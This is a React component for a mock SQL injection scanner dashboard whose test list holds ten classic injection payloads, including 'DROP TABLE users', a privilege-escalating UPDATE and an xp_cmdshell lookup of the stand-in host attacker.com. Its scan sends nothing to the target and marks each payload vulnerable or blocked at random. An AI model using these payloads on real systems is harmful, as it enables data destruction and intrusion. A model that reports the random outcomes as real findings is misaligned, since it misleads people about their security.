import { useState } from 'react';
import {
  ShieldAlert, ShieldCheck, Play, XCircle,
  AlertTriangle, CheckCircle2, Target, Zap
} from 'lucide-react';
import './SecurityScanner.css';

const INJECTION_TESTS = [
  { id: 1,  name: 'Classic Tautology',       payload: "' OR '1'='1' --",                 severity: 'critical', category: 'Auth Bypass' },
  { id: 2,  name: 'UNION Enumeration',        payload: "' UNION SELECT table_name FROM information_schema.tables --", severity: 'high', category: 'Data Extraction' },
  { id: 3,  name: 'Blind Boolean',            payload: "' AND 1=1 --",                    severity: 'high',     category: 'Blind Injection' },
  { id: 4,  name: 'Time-based Blind',         payload: "'; SELECT SLEEP(5) --",           severity: 'high',     category: 'Blind Injection' },
  { id: 5,  name: 'Stacked Queries',          payload: "'; DROP TABLE users --",          severity: 'critical', category: 'Destructive' },
  { id: 6,  name: 'Comment Strip',            payload: "admin'--",                        severity: 'medium',   category: 'Auth Bypass' },
  { id: 7,  name: 'Double Encoding',          payload: "%27%20OR%20%271%27%3D%271",       severity: 'medium',   category: 'Encoding Attack' },
  { id: 8,  name: 'Second Order Injection',   payload: "admin'; UPDATE users SET role='admin' WHERE 1=1 --", severity: 'high', category: 'Privilege Escalation' },
  { id: 9,  name: 'Error-based Extraction',   payload: "' AND EXTRACTVALUE(1,CONCAT(0x7e,version())) --",  severity: 'high', category: 'Data Extraction' },
  { id: 10, name: 'Out-of-band Exfiltration', payload: "'; EXEC xp_cmdshell('nslookup attacker.com') --", severity: 'critical', category: 'OOB Attack' },
];

export default function SecurityScanner() {
  const [scanning, setScanning]       = useState(false);
  const [progress, setProgress]       = useState(0);
  const [results, setResults]         = useState([]);
  const [done, setDone]               = useState(false);
  const [targetUrl, setTargetUrl]     = useState('http://localhost:5000/api');

  const startScan = () => {
    setScanning(true);
    setDone(false);
    setResults([]);
    setProgress(0);

    let i = 0;
    const interval = setInterval(() => {
      setResults(prev => [...prev, { ...INJECTION_TESTS[i], detected: Math.random() > 0.4 }]);
      i++;
      setProgress(Math.round((i / INJECTION_TESTS.length) * 100));
      if (i >= INJECTION_TESTS.length) {
        clearInterval(interval);
        setScanning(false);
        setDone(true);
      }
    }, 300);
  };

  const reset = () => { setResults([]); setDone(false); setProgress(0); };

  const detected  = results.filter(r => r.detected).length;
  const clean     = results.filter(r => !r.detected).length;
  const criticals = results.filter(r => r.detected && r.severity === 'critical').length;

  const sevColor = { critical: 'red', high: 'orange', medium: 'cyan', low: 'green' };

  return (
    <div className="scanner-page">
      {/* Config panel */}
      <div className="panel scan-config">
        <div className="panel-head-row">
          <div>
            <h3>SQL Injection Scanner</h3>
            <p>Run automated injection tests against your API endpoints</p>
          </div>
          <ShieldAlert size={22} className="header-icon" />
        </div>

        <div className="scan-form">
          <div className="scan-field">
            <label>Target Endpoint</label>
            <div className="url-input-wrap">
              <Target size={14} className="url-icon" />
              <input
                type="text"
                value={targetUrl}
                onChange={e => setTargetUrl(e.target.value)}
                placeholder="http://localhost:5000/api/query"
                disabled={scanning}
              />
            </div>
          </div>

          <div className="scan-actions">
            <button
              className={`scan-btn ${scanning ? 'scanning' : ''}`}
              onClick={startScan}
              disabled={scanning}
            >
              {scanning ? (
                <><span className="btn-spin-w" /> Scanning…</>
              ) : (
                <><Play size={14} /> Start Scan</>
              )}
            </button>
            {done && (
              <button className="reset-btn" onClick={reset}>
                <XCircle size={14} /> Reset
              </button>
            )}
          </div>
        </div>

        {/* Progress */}
        {(scanning || done) && (
          <div className="scan-progress">
            <div className="progress-meta">
              <span>Progress</span>
              <span>{progress}%</span>
            </div>
            <div className="progress-track">
              <div
                className="progress-fill"
                style={{ width: `${progress}%` }}
              />
            </div>
          </div>
        )}
      </div>

      {/* Stats row */}
      {done && (
        <div className="scan-stats-row">
          <div className="scan-stat-card scan-stat--red">
            <XCircle size={20} />
            <div>
              <strong>{detected}</strong>
              <span>Vulnerabilities Found</span>
            </div>
          </div>
          <div className="scan-stat-card scan-stat--orange">
            <AlertTriangle size={20} />
            <div>
              <strong>{criticals}</strong>
              <span>Critical Issues</span>
            </div>
          </div>
          <div className="scan-stat-card scan-stat--green">
            <CheckCircle2 size={20} />
            <div>
              <strong>{clean}</strong>
              <span>Tests Passed</span>
            </div>
          </div>
          <div className={`scan-stat-card scan-stat--${detected > 0 ? 'red' : 'green'}`}>
            {detected > 0 ? <ShieldAlert size={20} /> : <ShieldCheck size={20} />}
            <div>
              <strong>{detected > 0 ? 'VULNERABLE' : 'SECURE'}</strong>
              <span>Overall Status</span>
            </div>
          </div>
        </div>
      )}

      {/* Results table */}
      {results.length > 0 && (
        <div className="panel results-panel">
          <div className="panel-head-row">
            <div>
              <h3>Scan Results</h3>
              <p>{results.length} tests executed</p>
            </div>
            {done && (
              <span className={`overall-badge ${detected > 0 ? 'vuln' : 'safe'}`}>
                {detected > 0 ? <ShieldAlert size={12} /> : <ShieldCheck size={12} />}
                {detected > 0 ? `${detected} Vulnerable` : 'All Secure'}
              </span>
            )}
          </div>

          <div className="results-table">
            <div className="table-header">
              <span>#</span>
              <span>Test Name</span>
              <span>Category</span>
              <span>Payload</span>
              <span>Severity</span>
              <span>Status</span>
            </div>
            {results.map((r, i) => (
              <div key={r.id} className={`table-row ${r.detected ? 'row--vuln' : 'row--ok'}`}
                style={{ animationDelay: `${i * 0.05}s` }}>
                <span className="cell-num">{r.id}</span>
                <span className="cell-name">{r.name}</span>
                <span className="cell-cat">{r.category}</span>
                <code className="cell-payload">{r.payload}</code>
                <span>
                  <span className={`sev-dot sev-dot--${sevColor[r.severity]}`} />
                  <span className={`sev-text sev-text--${sevColor[r.severity]}`}>
                    {r.severity.toUpperCase()}
                  </span>
                </span>
                <span>
                  {r.detected ? (
                    <span className="status-vuln"><XCircle size={13} /> DETECTED</span>
                  ) : (
                    <span className="status-safe"><CheckCircle2 size={13} /> BLOCKED</span>
                  )}
                </span>
              </div>
            ))}
          </div>
        </div>
      )}

      {/* Empty state */}
      {results.length === 0 && !scanning && (
        <div className="scan-empty">
          <Zap size={40} className="empty-icon" />
          <p>No scan results yet</p>
          <small>Click "Start Scan" to run automated SQL injection tests.</small>
        </div>
      )}
    </div>
  );
}
